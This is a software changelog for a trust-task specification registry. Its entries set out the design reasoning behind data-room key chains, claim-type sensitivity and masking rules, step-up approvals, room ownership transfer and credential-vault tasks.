  ## list — where a roomId comes from

  Every other room task takes a `roomId` the caller already knows, and nothing
  said where. A surface could act in a room it was told about out of band and
  could not show a principal their own rooms.

  It reports two epochs per room, and neither alone is enough: `epoch` behind the
  room's own means a commit was not delivered; `earliestReadableEpoch` equal to it
  means the chain has not arrived. Different repairs, and without both a member
  reads "less than I expected" as loss rather than as delivery.

  **Key custody, not membership.** A principal may hold a good VMC for a room whose
  Welcome never came — absent here, correctly. And a key holder not yet told of a
  removal still opens what it already had, which is what removal has always meant.
  A consumer MUST NOT present this as authority to act.

  Nine negative-space fixtures. The sharpest is `list` refusing a `roomId` filter:
  that would turn it into "is my principal in THAT room", a different question
  with no authorization story of its own.



### Specifications

- **persona/_shared**: The agent serves this table now (#398)

§6 still asked "Should the agent serve this table? … worth doing when the first
  extension type ships, not before" — and `persona/claim-types/list/1.0` shipped
  in #390, with the agent serving it since VTI #1315. A reader arriving here today
  would conclude the task does not exist and compile in a copy, which is the thing
  it was built to stop.

  The answer moves to the top, where a reader looking for the table will be,
  rather than living only in a resolved-questions list: a client SHOULD read the
  maintainer's own copy. This document stays the normative account of what the
  table means; the task is how a client learns what one agent's table says,
  including extension types its build predates.

## 0.17.6 — 2026-09-08


### Added

- **auth/step-up/approve-response**: Add a recorded status for a bound approval (#391)
- **persona/claim-types/list**: Serve the claim-type registry (#390)

CLAIM-TYPES.md §6 deferred this until "the first extension type ships". The
  reasoning has not survived contact with the copies: both implementations
  vendored the table, between them they found four holes in it, and each fix
  became a pull request against two repositories that do not own the data. The
  cost being deferred is paid per change, not once.

  The response carries `unregistered` and `strictness` as REQUIRED, not just the
  entries. §4 rule 3 takes the longest registered prefix and the floor and keeps
  whichever is more protective — a client cannot compute that from entries alone,
  and one that hard-codes the floor or the ordering cannot be tightened by a
  maintainer that raises it.

  Exact tokens and family prefixes appear undistinguished, because marking them
  would invite a client to walk only one kind — the hole that let a gated family
  be escaped by inventing a member.

  Authorization is any authenticated caller: the response is a constant, and both
  of the usual answers refuse a caller that legitimately needs it.

## 0.17.5 — 2026-09-07


### Specifications

- **rooms**: An epoch key chain, so joining a room means being able to read it (#387)

A record is sealed under the storage key of the epoch current when it was
  written, and a group key schedule offers no way to derive an earlier epoch's key
  from a later one. That property is what makes removing a member mean something.
  It also means that, left alone, the first membership change makes every record
  already in the room unopenable by everyone — the writer included.

  A room is a library rather than a message stream. What was written is supposed
  to stay readable to whoever is in the room, and a new member joining an
  apparently empty room is the same defect seen from the other side.

  ## The chain

  `rooms/epoch/mint` gains an optional `link`: the outgoing epoch's storage key
  sealed under the incoming one. Minting is the only moment at which one party
  holds both, so it is the only moment the bridge can be made.

  `rooms/epoch/chain` is new — a member fetches the accumulated rungs from the
  host and walks them backwards. Backwards only: a member holding an earlier key
  still derives nothing later, so removal stays exactly as forward-only as
  `rooms/epoch/mint` already describes.

  Rungs are ciphertext under keys no host holds. A host stores them and learns the
  number of epochs a room has had, which the room's epoch number told it already
  — which is why this is a host-served read rather than something the room's owner
  must be online to answer.

  ## Why epoch/ and not keys/

  Every `rooms/keys/*` task terminates at a KeyHolder or an Oracle — a member's
  own agent, in the family that exists so keys never travel. Every host-served
  task is under `create`, `epoch`, `owner` or `records`. This one is
  Member → Host and is epoch bookkeeping, so it belongs beside `epoch/mint`.

  ## What it costs, and where that is chosen

  A chain means a member's current key reaches every retained epoch, so
  compromising one member's current key exposes the room's retained history rather
  than only what came after. That is the cost of a library and it is real. It is
  not chosen by this task: a room that made the other choice produces no rungs, and
  `chain` returns an empty array for it. `link` is optional for that reason as
  well as the mechanical one — it was added to an already-published version, where
  requiring it would break every conforming producer.

  ## Additive, and the struct literals

  `link` on `MintEpochPayload` and the new `EpochLink` shared type are additive
  on the wire, but generated Rust types are plain structs with public fields, so
  existing `MintEpochPayload { .. }` literals need the new member.

  Negative-space fixtures accompany both specs — the rooms family had none, and
  nothing else tests a schema's rejections.

## 0.17.4 — 2026-09-07


### Specifications

- **provision**: Separate where an admin lives from how far it reaches (#385)

`provision/integration` writes the minted admin's ACL entry naming the
  target context, and there is no way to ask for any other shape. That is
  right for every integration-class consumer — a mediator acts where it was
  provisioned — and it makes one consumer unrepresentable: an operator
  console, whose whole job is administering the maintainer, needs an entry
  with no context list at all.

  The obvious spelling, making `context` optional to mean "everywhere", is
  the wrong one. A console still has to keep its own configuration
  somewhere, and that somewhere is one ordinary context; dropping `context`
  would leave it with nowhere to put it, and would collapse "provision me
  everywhere" and "provision me wherever you like" into the same document.

  So `adminScope` is a second axis beside `context`, not a replacement for
  it: `context` says where the admin DID is minted and where its owner
  keeps its configuration, `adminScope` says whether the ACL entry names
  that context or nothing at all. `context` is resolved on every request
  either way.

  Two MUSTs come with it. `unrestricted` is refused with `forbidden` unless
  the relayer is itself a super-admin, because routing a grant through a
  provisioning maintainer does not launder authority the caller does not
  hold. And the outcome is echoed as `summary.adminScope` rather than
  inferred from the ask — a maintainer that predates the member ignores it
  and writes a context-scoped entry, which is otherwise indistinguishable
  from success. `summary.context` is echoed for the same reason: a producer
  that omitted `context` and let inference run currently has no way to learn
  where it landed except by guessing at the maintainer's layout, which is
  precisely the thing the inference rules exist because it cannot do.

- **persona**: The step-up approval is the maintainer's state, not the request's (#384)

#377 said `present` must refuse a `stepUp` claim when "no fresh approval bound
  to that previewId **accompanies the request**". The request has no member to put
  one in — `present` carries `contextId`, `previewId`, `challenge`, `mint` and
  `ext` — so the rule as written was unimplementable, and the implementation found
  it immediately.

  The fix is not a new member. **An approval a producer carried would be a bearer
  token**, and a bearer token authorising a disclosure is replayable by whoever
  holds it — the property the single-use `previewId` exists to deny. So the rule
  now says what it should have said: the maintainer holds the approval, bound to
  the preview, sharing that preview's lifetime. Consumed with it, expired with it,
  and unable to outlive the decision it belongs to.

  Also stated explicitly, because it is what makes the error retryable and was
  previously only implied by the error's own description: the refusal MUST NOT
  consume the preview.

- **persona**: Say what kind of prefix rule 3 means (#382)

The VTA implementation asked, and the answer was not written down: is the
  "longest registered prefix" matched over bytes or over dot segments?

  It matters because **the same task answers the same question differently a few
  lines away.** `attribute/list`'s `typePrefix` is explicitly a byte comparison
  over UTF-8 and says so — "a prefix that ends mid-segment is a byte comparison
  like any other" — so an implementer meeting that first would reasonably carry it
  into §4, and `paymentology.card` would join the `payment` family.

  Rule 3 can only tighten, so that reading yields spurious strictness rather than
  a leak: an unrelated token gated behind a step-up nobody asked for. Wrong, and
  worth stating, without pretending it was a hole.

  Also stated: a proper prefix, so a token is not its own prefix — rule 2 has
  already answered for an exact match, and a token compared against the floor
  would contradict "an exact entry is used as written".

  And a note for whoever extends the table: **"longest" is not currently
  observable.** No two nested families disagree on any axis, and the floor is
  already maximal on `sensitivity` and `mask`, so rule 3 can only move `release`
  today — a shortest-prefix implementation passes every outcome these entries can
  express. The rule is written for the table that adds `payment.crypto` with a
  treatment of its own, and an implementation should be tested on the mechanism
  rather than on a result the current entries make unobservable.

  Third round of gaps found by implementing this table rather than reading it.

## 0.17.3 — 2026-09-07


### Specifications

- **persona**: Say what a mask does at its two edges (#380)

Two clients implemented this table independently and both met the same two
  questions, neither of which `maskStyles` answered.

  **A value shorter than the tail a style keeps.** `last4` of a four-character
  value is the value — a four-digit card number printed whole is not a masked card
  number. Both clients masked in full. Now stated.

  **Whether a mask tracks the value's length.** Both drew a fixed run, and the
  reasoning is worth keeping rather than rediscovering: a run of one character per
  character hidden publishes the length of a passport number, a date of birth or a
  card, which is what the mask was drawn to withhold and is often enough to
  identify the format on its own. The exact width is the client's; that it does
  not vary with the value is not.

  They guessed alike, which is luck rather than a specification — and the third
  implementation is the one that would have differed.

  Also stated for `emailLocal`: a value with no local part or no `@` is masked in
  full rather than guessed at.

## 0.17.2 — 2026-09-07


### Specifications

- **persona**: A claim-type registry, and the two axes that key on it (#377)

* feat(persona): a claim-type registry, and the two axes that key on it

  A holder's attributes carry a type, a value and a provenance, and nothing that
  says how carefully to handle either. Every consumer therefore decides for
  itself whether a card number is shown in the clear — which is to say, nobody
  decides.

  Four mechanisms wanted somewhere stable to attach to: a mask format, a
  sensitivity default, a release requirement, and any mapping to an external
  vocabulary. All four key on the claim type, and the claim type had a *pattern*
  but no *registry* — nothing distinguished `phone.mobile` from `mobile.phone`,
  and both validated.

  ## The registry

  `claim-types.json` names 26 core tokens with, for each, the expected
  `valueType`, a sensitivity, a release requirement, a mask style, whether it is
  in the minimum set, and the OIDC standard claims it answers.
  `CLAIM-TYPES.md` carries the reasoning.

  It does not change the decision `ClaimType` already records — the token stays
  ours, and external vocabularies are mappings applied at presentation. It
  *records* those mappings rather than adopting one, and keeps the two properties
  no flat vocabulary has: a hierarchy (so `payment.*` classifies a family without
  enumerating it) and an open `x:` namespace.

  ## Three axes, kept apart

  - **sensitivity** — how carefully a value is shown *to its own holder*
  - **release** — what it takes to let it *leave*
  - **linkability** — what it *costs* once gone (already computed, by
    `correlation/analyze`)

  A payment card is highly sensitive, release-gated and barely linkable — every
  card number is unique, so knowing one tells a second verifier nothing about the
  first. A passport number is all three. Reading any one as a proxy for another
  builds a consumer that hides the wrong things and warns about the wrong things.

  ## Store the override; derive the default

  `Attribute.sensitivity` and `Attribute.release` are optional, and their absence
  means *the holder did not decide* — not `normal`. A consumer resolves absence
  from the registry, and `attribute/put` MUST NOT persist a resolved default in
  its place: an attribute that recorded one would keep it after the registry
  tightened, so a reclassification would protect new attributes and leave the
  existing ones exposed.

  An unregistered or `x:` token resolves to the conservative answer. That is where
  "absence is most restrictive" belongs — applied to a vocabulary nobody has
  reasoned about, not to an unset field on a known type, where it would mask every
  legal name and teach holders to reveal reflexively.

  ## The half that is not cosmetic

  `attribute/list` gains `includeSensitive`. A listing that asked for values still
  omits the plaintext of a `high` attribute unless it also asks for those.
  Separate from `includeValues` because the two escalations answer different
  callers: a picker wants every name and no card number.

  Masking a value already received defends a screen. It is no defence at all
  against a log, a crash dump, or the memory of the process holding it — the
  control that matters is the one deciding whether the plaintext is sent.

  ## Release, enforced where it can be

  `disclosure/present` MUST refuse a `stepUp` claim without a fresh approval bound
  to **that `previewId`** — `stepUpRequired`, retryable, and the preview is not
  consumed, since refusing for want of an approval must not cost the holder the
  decision they already made. Binding to the session instead would turn "each
  time" into "once per login", which is the whole of what the requirement asks
  for.

  ## Also: whoami reports capabilities

  Effective, not stored — the question is "what may I do", and an entry that
  narrows nothing means everything its role implies.

  Without it a client seeing only roles and scopes cannot tell whether a caller
  holds a capability its role does not imply, so it must either refuse a caller
  the service would honour or offer every action and let the service refuse.
  Both are live problems: the console does the former today.

  The persona conventions state the rule this sits under — **a response may name
  identity; it may not carry identity.** whoami answers what a producer may do,
  never who they are made of.

## 0.17.1 — 2026-09-06


### Documentation

- **persona**: Say why a context-local value carries no provenance (#374)

`persona/local/profile/put/1.0`'s inline entry is `{type, valueType, value,
  label?}` — narrower than a pool profile's inline entry, which also carries
  `provenance` and requires it. The spec explains the missing `ref`, pinned
  and override forms at length and says nothing about this one, so the reader
  is left to decide whether it is a rule or an oversight.

  It is a rule, and a load-bearing one. A `credentialBacked` provenance names
  a `credentialId` and a `claimPath`, and a value authored inside a context
  has nowhere to put either — so a context-local value is self-asserted by
  construction, and that is what a maintainer must present it as. It is the
  same boundary the missing reference forms enforce, one member along: those
  stop a context-authored object acquiring pool *reach*, this stops it
  acquiring an issuer's *authority*, asserting that a value is attested when
  no credential was ever checked, over a value the issuer never saw.

  Written down because the absence is doing work that only its author can
  currently see. An implementer meeting a required `provenance` in the
  disclosure response and no way to supply one from a local profile has to
  invent an answer; and the next reader, finding a member here that its
  sibling has, could reasonably conclude it was forgotten and add it — which
  would be a privilege escalation dressed as a convenience.

  Prompted by implementing it: OpenVTC/verifiable-trust-infrastructure#1268
  had to supply `SelfAsserted` at the mapping boundary with the reasoning in
  a code comment, which is the wrong place for a rule every implementation
  needs.

  No schema change — a description, one normative sentence, and the
  regenerated doc comments. Bindings conformance: 403 specs against 403 TS and
  398 Rust modules, all agree.

## 0.17.0 — 2026-09-06


### Fixed

- **persona**: A resolved profile entry is not a pool record (#370)

* fix(persona)!: a resolved profile entry is not a pool record

  `persona/profile/get/1.0` types each entry of its `resolved` array as the
  shared `Attribute` — the pool record shape, which requires `attributeId`,
  `version` and `updatedAt`.

  An `inline` profile entry has none of the three. It is a value the holder
  keeps in one profile and nowhere else, so there is no pool attribute to
  have an id, a version or a last-write time; that is the entire reason
  inline exists. The response therefore cannot describe a profile containing
  one, and a maintainer implementing it is left choosing between two
  dishonest answers: synthesise an `attributeId`, which is a false claim
  about where a value lives, or omit the entry, which returns a profile that
  appears to present less than it does — the failure this family is built to
  prevent.

  Found by an implementation driving `profile/get` end to end. It is the
  second defect of this shape in the persona family, after #367, and both
  have the same cause: a *projection* borrowing the shape of the *record* it
  projects from. They are not the same thing, and the difference shows up
  exactly where the projection carries something the record cannot.

  So `resolved` gets its own definition. `ResolvedClaim` requires `type`,
  `valueType` and `provenance` — everything a projection always has — and
  makes the three pool members optional, where their absence now says "this
  value is inline". Their presence stays informative: `version` beside a
  pinned entry is what lets a holder see that a profile is frozen at v3
  while the pool has moved on.

  A new normative requirement says the rest out loud: return every entry
  including inline ones, never omit an entry you cannot fully describe, and
  never synthesise an identifier for a value that has none.

## 0.16.11 — 2026-09-05


### Specifications

- **persona**: Attribute.value is OPTIONAL, so the default listing is representable (#367)

The schema required `value` while its own description said the member is
  absent in two situations. That contradiction made the DEFAULT path of
  persona/attribute/list unrepresentable: `includeValues` defaults to false
  precisely so a picker can render the pool without decrypting every fact in it,
  and a maintainer taking that path had to choose between disclosing every value
  in bulk and emitting a non-conformant response.

  The same contradiction blocked the other documented case — a credential-backed
  value that could not be re-derived, which is returned carrying `stale` so the
  holder learns a claim has stopped being presentable rather than seeing a pool
  that looks smaller than it is.

  Found by a conformance witness in verifiable-trust-infrastructure while wiring
  the family: the witness for the default listing would not round-trip. Which is
  what witnesses are for — the defect was in the schema, not the implementation,
  and nothing else would have caught it before the first non-disclosing read
  went out.

  Both bindings regenerated; conformance checks 403 specs against 403 TypeScript
  and 398 Rust modules.

- **rooms**: The Consent/purpose section six specs shipped without (#365)

The Security & Privacy lint landed 2026-08-26 (#273). These six specs landed
  between 3 and 5 September, each carrying `Data carried`, `Correlation` and
  `Retention` but not `Consent/purpose`. That is not the debt the allowlist is
  for — its own message says it is "only for content predating this lint" — so
  the fix is to write the sections, not to list the specs.

  Each says what the disclosure is for, what records the basis, and where the
  purpose stops. What the six have in common is that the interesting part is the
  limit:

  - `rooms/records/curate` — the `reason` is addressed to the room, not to the
    record's author, who is neither asked nor notified; and no consent withdrawn
    here reaches an export taken before the retraction.
  - `rooms/owner/claim` — the consent authorizing a claim was given in advance by
    the previous owner, and a nomination with no expiry cannot be withdrawn by an
    owner who has stopped, which is definitionally what a dormant owner has done.
    The room's other members are not party to it.
  - `rooms/owner/transfer` — the outgoing owner's consent is contemporaneous; the
    incoming owner's is not recorded at all, and the specification defines no
    member through which they accept or decline a role that carries quota, abuse
    and lifecycle obligations.
  - `rooms/keys/commit` — there is no per-commit decision to make. A member who
    does not apply one has declined nothing; consent operates at the boundaries
    of membership, not on each epoch inside it.
  - `rooms/keys/key-package` — minting is not joining, the expiry is a purpose
    bound rather than housekeeping, and reuse across rooms is a disclosure the
    party never made and cannot detect.
  - `rooms/keys/welcome` — consent reaches the member's own key-holding agent and
    no further, which is why a `private` room's Welcome is not routed through the
    host: accepting an invitation is not consenting to the host learning you are
    in the room.

  Prose only. No front matter, schema, or generated code moves.

  Also turns on TT_STRICT_SECURITY_PRIVACY in the CI build. With these six
  written the non-allowlisted count is zero, so strict mode passes today and
  fires only on a spec added without the section — the allowlist is closed to new
  content by definition. It was six specs in three days that made the case: the
  warning was invisible in a green build, and nothing else would have caught
  them. Negative-tested by removing one section and confirming the build fails.

## 0.16.10 — 2026-09-05


### Added

- **persona**: A holder's own identity, composed once and disclosed under control (#360)

* feat(persona): attribute pool — shared schema and attribute/put

  First slice of the persona family: the holder's own identity attributes,
  agent-scoped above the context boundary.

  The shared schema carries the family's load-bearing definitions — the three
  provenance kinds, the four profile-entry forms, the proof-rung ordering, and
  the two-scope rule that keeps a context-scoped caller from reading the pool.

  attribute/put establishes the pattern: holder-authorized and unscoped,
  value validated against its declared type, credential-backed provenance
  resolved at write time so an attribute cannot read back stale forever, and an
  advisory correlation count returned on the write so a builder can warn while
  the holder is still composing.

- **rooms/owner**: Transfer and claim, so a room outlives one person (#359)

§10 of the data-rooms design was the last part with no specification.
  Ownership there is load-bearing for liveness, not just administration: a
  room's owner is its sole committer, so a room with no reachable owner
  cannot advance an epoch, cannot be renewed, and lapses to read-only. One
  person becoming unreachable ends a shared space.

  Two tasks, not one with a flag. They end the same way and differ in
  everything else - who initiates, what authorizes, and whether the room
  has to have lapsed. Collapsing them would mean either a transfer that
  waits for a lapse or a claim that works while the owner is still
  renewing, and both are wrong.

  There is deliberately no nominate task. A nomination is a credential the
  room issues and the claimant presents, the same shape as an invitation
  and for the same reason: a host keeping a roster of successors would hold
  part of the room's authority structure, and the room could no longer move
  hosts without rebuilding it. The consequence is that 'no successor' and
  'the successor has not claimed yet' are the same observation to a host -
  which is fine, because both resolve identically when retention runs out.

  A claim is an ACT, never an automatic promotion, and that is not
  ceremony. An automatic one is an ownership change nobody performed: no
  actor to audit, no moment to point at, and an owner who returns finds the
  room changed hands with no event to examine.

  Three conditions, all required, each closing a different route to a
  takeover: a nomination the room itself issued naming this claimant; the
  room dormant rather than merely lapsed, so the grace window has passed
  and the owner has had their notice; and the claimant already a member,
  because a successor who cannot commit inherits a room they cannot renew.

  Renewing cancels a pending claim, and that is the property worth
  noticing: the defence against a hostile claim is the same act as ordinary
  use. An owner who was merely away fixes it by doing what they would have
  done anyway - nothing revoked, no dispute raised.

  Transfer requires the incoming owner to be a member for the same reason.
  Handing someone a room they cannot renew looks like success and produces
  a room that lapses on schedule a year later with nobody able to save it.

  Three things the Security sections say plainly. A transfer does NOT
  remove the outgoing owner - they keep whatever their credentials confer,
  usually still admin, so handing over and leaving are two more acts. Every
  credential stays valid because the room's identifier does not change,
  which is the whole reason a room has an identifier of its own rather than
  borrowing its owner's. And the host is not an arbiter: it records what an
  authorized party told it, and ownership of an identifier is settled by
  whoever controls that identifier, not by a service that stores
  ciphertext.



### Documentation

- Base every example on the registered acl/change-role task (#356)

SPEC.md, both READMEs, the loopback example and the framework unit tests
  all illustrated themselves with `kyc-handoff/1.0`, a slug that has never
  been registered. Three consequences, in increasing order of cost:

  - `https://trusttasks.org/spec/kyc-handoff/1.0` is a live URL in the
    Abstract and in five worked examples. It resolves — the registry site
    serves the SPA for any /spec/ path — and rendered `acl/change-role`,
    the alphabetically first entry, because SpecPage fell back to
    `TT_TASKS[0]` for an unresolvable slug. A reader following the URL in
    §1 got a complete, confident page for a different task.
  - No example could be checked against anything. The build validates every
    fenced JSON block against the framework envelope schema; a payload
    naming a slug with no schema was structurally unverifiable.
  - The `trust-task-error` extended-code example was non-conforming: it
    answered an ACL request with a `kyc-handoff:`-namespaced code, which
    §8.5 forbids in the same breath as it defines namespacing.

  Everything now names `acl/change-role/0.1`, whose payloads validate
  against its published schema, whose error codes are the two it declares,
  and whose REQUIRED `proof` the examples honour. Appendix A is reproduced
  from that registry entry rather than invented. The framework parser tests
  that used the slug as an arbitrary string now use real ones —
  `trust-task-discovery` and `trust-task-control` where a single-segment
  slug is the point.

  SpecPage is strict as a result: an unregistered slug, or a known slug at
  an unknown version, renders a not-found page offering the versions that
  do exist, the way BindingSpecPage and CeremonyPage already did. The
  lookup moved into a hook-free wrapper so a route that stops resolving
  unmounts the detail view rather than changing a mounted component's hook
  count.

  SPEC.md is also maintained canonically at trustoverip/dtgwg-trust-tasks-spec;
  the matching change lands there in parallel.



### Fixed

- **rooms/owner**: A host cannot see the MLS group, so stop implying it can (#361)

Both tasks required a host to check that a party is a member of the
  room's group. A host holds no roster and no group state, so neither check
  was implementable as written. Found while starting the implementation,
  which is what implementation is for.

  claim now carries a presentation. The host has exactly one membership
  signal available - the VMC the room itself issued - and the claim payload
  did not ask for it, so condition 3 was unimplementable and the claimant's
  own standing went unverified. It is now required, and it is the same
  presentation every other room task carries.

  The spec is also exact about what that proxy is worth: a party removed
  from the MLS group while still holding an unexpired VMC would pass. That
  gap closes by revoking the credential, which is the room's job, not the
  host's. Better said than implied.

  transfer moves the obligation to the party who can discharge it. The
  incoming owner is not the one making the request, presents nothing, and
  may be someone the host has never seen - so 'MUST refuse if not a member'
  asked a host to judge a third party from no evidence. The requirement is
  now on the transferring owner, who can see the group; a host that can
  independently establish non-membership MAY still refuse, and one that
  cannot MUST NOT invent a check or treat its own ignorance as evidence.

  That last point is the same boundary the rest of the family draws,
  arriving from an unfamiliar direction: a host verifies what is presented
  to it, and a claim about a third party is not that.

## 0.16.9 — 2026-09-04


### Added

- **rooms/keys**: How a group reaches a key-holding agent (#355)

rooms/keys/open assumes something nothing specified: that a key-holding
  agent HAS the room's MLS group. An oracle that opens records cannot open
  anything until a group arrives, and nothing said how one does. Three
  tasks, because there are three distinct steps with three distinct
  authorization stories.

  key-package - the joining side mints. Per room, never reused across
  rooms: a KeyPackage is a stable public identifier, so the same one
  offered to two rooms tells anyone who sees both that one party is in
  both, which is the linkage a private room exists to deny arriving
  through the door rather than the wall. The mint is not free either - the
  recipient retains the private half against a Welcome that may never
  come - so a key-holder should require an invitation and bound how long
  it keeps an unused one.

  welcome - the owner delivers, and the INVITATION is what makes it
  acceptable. A Welcome carries a group's secrets; anyone able to reach a
  key-holder could otherwise push group state into it. Joining a room is
  already a two-party act and the VIC is already the consent artefact, so
  this is where that consent stops being ceremonial. A recipient with no
  matching unconsumed invitation MUST refuse, and MUST consume it on
  success. Joining twice is refused rather than merged: two group states
  for one room is a condition nothing downstream can resolve, and choosing
  wrong returns 'did not open' for a record the member can plainly see.

  commit - the half that is easy to forget and impossible to omit. A
  Welcome gets an agent in once; commits keep it there, and an agent that
  misses one is stuck at its last epoch and can open nothing sealed after
  it - surfacing as 'this record does not open', which reads like
  corruption rather than a missed message. Strictly in order: a replay is
  success with the epoch unchanged (a retry that failed would make every
  unreliable transport a liveness problem), a gap is refused with the
  recipient's actual epoch so the sender resumes rather than guesses. The
  epoch is in the payload rather than parsed out of the commit so a
  recipient can tell replay from gap before doing cryptographic work on a
  message it may not want.

  Two things stated rather than left to be discovered.

  Fan-out is O(n). MLS's logarithmic property is the SIZE of a commit, not
  the number of recipients. On open and attributed a host may carry them;
  on private it must not, and the owner fans out directly - so on that tier
  membership changes need the owner online. That is a real cost of the
  private tier and it belongs in the specification.

  Routing a Welcome discloses membership. Whoever carries it learns that
  this key-holder is joining this room, which is exactly what a private
  room withholds - so on that tier the host is off the path entirely
  rather than trusted not to look. Same rule, same reason, as the
  invitation itself.

  Who may commit is decided inside the group: a recipient verifies against
  the group state it already holds, never from an access-control list of
  its own. And none of this is authorization - holding a group's keys lets
  an agent decrypt; what it may DO comes from the room's authority
  credentials, checked separately.

- **rooms/records/curate**: A member changes a record's standing (#354)

A data room could be written to and read from, and a member who had put
  something in it by mistake had no answer. The rooms family had no way to
  demote, retract, restore or pin a record.

  Separate from rooms/records/put for two reasons, and the second is the
  load-bearing one.

  A record's standing is not its content. On an attributed or private room
  a host cannot read what it stores, so 'replace this record with the same
  content marked deprecated' would make the member re-seal and re-upload a
  body the host already holds, for a change that says nothing about the
  body. Curation carries no content in either direction.

  And curate is its own authority action, deliberately not implied by
  write: deciding what a room's shared knowledge is worth is a different
  grant from the ability to add to it. A community can hand an agent write
  - let it record what it learns - without handing it the standing to
  demote what a person wrote.

  Retraction is a tombstone, not an erasure. A host MUST drop the body and
  MUST keep the key, version and epoch: dropping the body is what the
  member asked for, and keeping the rest is what makes incremental sync
  converge - a caller that never saw the tombstone resurrects the record on
  its next full rebuild, which is why list returns them. active is refused
  for a retracted record rather than reporting a success that restored
  nothing.

  Permanent removal is out of scope on purpose. It breaks convergence for
  every caller that has not synchronised past the tombstone, so it belongs
  to a host's retention lifecycle and not to a member's curation verb.

  Curation assigns a new version. A demotion others are expected to
  converge on is a change like any other, and one that left the version
  alone would be invisible to every sinceVersion watermark in the room.

  pinned is orthogonal to status - 'what matters here' and 'is this still
  current' are different questions, and a room may well want its superseded
  canonical decision kept in view.

  The Security section says plainly that a retraction is not a deletion and
  that a surface presenting it as erasure is making a promise the protocol
  does not keep; and that curate is a censorship surface, which is exactly
  why it should not arrive as a side effect of being able to write.



### Specifications

- **device**: Register roomPresent and roomOpen capabilities (#351)

The rooms/keys oracle pair (#349) says an implementation checks whatever
  authorization the principal granted, and leaves the shape of that grant
  to the implementation. Where it is a device capability, there should be a
  registered value rather than a private one per implementation - that is
  what the shared Capability enum is for, and both values are additive, so
  a consumer that does not recognise one ignores it.

  Two values, not one. Producing a presentation and decrypting a record are
  different powers: an agent that indexes a room should not thereby be able
  to read it.

  Both are separate from sign. An agent that may ask for a scoped,
  audience-bound presentation is not thereby an agent that may sign
  anything at all with its principal's key - and gating either task on the
  generic signing oracle would grant strictly more than it needs, which is
  the opposite of what an oracle is for.

  Each spec's Consent/purpose section now names its value, since that is
  where an implementer reading the task will look.

## 0.16.8

### Added

- **rooms**: `rooms/keys/{open,present}` — the oracle pair that lets an agent use a data room
  without holding its principal's keys or credentials. `open` returns plaintext, `present`
  returns a presentation scoped to one action and audience; neither returns key material.

## 0.16.7

### Added

- **rooms**: the new top-level `rooms/*` family — `create`, `records/{put,get,list}`,
  `epoch/mint` and its `_shared` types. Data rooms are governed by credentials the room
  issues rather than by host state, so a host verifies presentations and keeps no member
  list. The authority chain is presented whole (leaf first, max 8 links, never
  dereferenced), a `private` room presentation must carry a same-subject binding, and reads
  present exactly as writes do.

## 0.16.6

### Added

- **device**: Four `Capability` values the registry was missing —
  `signTrustTask` and `credentialWrite` (already served by the reference
  implementation, never in the schema) and `memoryRead` / `memoryWrite` (new,
  splitting a gate that was previously binary). Added to `device/_shared/0.2`
  as camelCase and to `device/_shared/0.1` as kebab-case, each in its own
  version's convention. Additive: new modules and types, nothing existing removed or reshaped.

## 0.16.5 — 2026-09-01


### Added

- **vta**: Propose vta/credentials/list, so an issuer can see what it issued (#342)
- **vtc**: A task that returns a member's credential bodies (#341)

## 0.16.4 — 2026-09-01


### Added

- **vault**: Specify the vault/credentials family from its implementation (#338)

* feat(vault): specify the vault/credentials family from its implementation

  Eight tasks — receive, query, get, archive, unarchive, delete, restore,
  purge — are dispatched by `vta-sdk` and driven by `pnm cred-vault`, and none
  of them has an entry under `specs/`. The registry generates no bindings for
  what it does not know about, so every TypeScript consumer that wants the
  holder-side credential store has to hand-transcribe the shapes out of the
  Rust: a copy that drifts, silently, in the direction of whatever the reader
  guessed.

  This writes the family down. The shapes are read out of the implementation
  rather than invented, so `status: draft` is honest — the aim is to stop the
  contract being recoverable only by reading someone's service code, not to
  foreclose the working group changing it.

  Three properties the implementation enforces and prose has to carry, because
  a consumer that misses them writes something unsafe that still validates:

  - **Query refuses an unconstrained filter.** An empty filter returns the shape
    of the holder's whole life — every community, every role, every issuer. A
    consumer granted read access to answer one question does not thereby acquire
    the right to ask all of them, and `includeArchived` / `includeDeleted` are
    modifiers that deliberately do not satisfy the ≥1-filter rule.
  - **Descriptors never carry the body.** Query enumerates, get discloses, and
    they are separate tasks so the far narrower act of reading credential
    contents stays separately authorised and separately recorded. `get` is the
    only member of the family declaring `discloses: secret`.
  - **Not-found and not-yours give the same answer.** Distinguishing them lets a
    consumer map another context's vault one identifier at a time.

  Validity and archival lifecycle are documented as orthogonal, because they
  are: a credential can be `valid` and `archived`, or `revoked` and `active`,
  and a consumer that collapses the two axes mis-renders its own wallet.

  Two constraints found while writing these, both worth knowing:

  - A top-level `anyOf` is not usable in this registry. typify renders it as an
    untagged enum the generated example cannot deserialize into, and
    json-schema-to-typescript widens the type to an index signature — which
    would have let TS consumers write payloads that typecheck and then fail
    validation. Query's ≥1-filter rule is therefore stated as a requirement on
    the maintainer with its own error code, and the spec says why rather than
    leaving the absence to look like an oversight. No other spec in the registry
    uses a top-level `anyOf`.
  - `default` on a boolean breaks the generated round-trip test: typify
    materialises the value, and the example no longer matches itself. Defaults
    are stated in prose here, matching the registry's existing specs.

  Every spec carries `payload.invalid-examples.json`, so the negative space is
  tested rather than assumed — including fixtures for the enumeration shapes and
  for a consumer trying to declare a `purpose` that the maintainer derives.

  Found while building a browser-based VTA management console, whose
  credentials pane currently renders an explicit "this waits for the bindings"
  notice rather than hand-copying these shapes.

## 0.16.3 — 2026-08-28


### Added

- **consent**: Specify consent/approve-request/0.1 with proof REQUIRED (#331)

The prompt an agent's home service pushes to a designated approver, asking a
  human whether the agent may act on one conversation. It was already being
  sent — by OpenVTC's VTA, over DIDComm to the approver's device — with no
  published schema on either side and no registry page a second
  implementation could work from.

## 0.16.2 — 2026-08-27


### Fixed

- **ts**: Regenerate the provision/integration/0.3 binding (#326)

#324 corrected the schema — `required` named a `digest` the 0.2→0.3 rename had
  already removed from `properties` — and regenerated the Rust bindings. It did
  not regenerate the TypeScript ones.

  So `trust-tasks-ts` still shipped `"digest"` in `required` for both the request
  and response schemas while `trust-tasks-rs` no longer did. `check-bindings`
  caught exactly that: "the request schema shipped by trust-tasks-ts and the one
  shipped by trust-tasks-rs are not the same document … the two libraries would
  disagree about which payloads conform."

  `npm run build-ts-bindings`, two lines removed, nothing else moved. The TS half
  now carries the same unsatisfiable-schema fix the Rust half got.

  Worth noting for the next schema change: a spec edit needs *both* generators
  run. The Rust one is `cargo run -p trust-tasks-codegen`, the TypeScript one is
  `npm run build-ts-bindings`, and only running one leaves the two libraries
  disagreeing about the wire contract — which is what `check-bindings` exists to
  catch and did.

## 0.16.1 — 2026-08-27


### Other
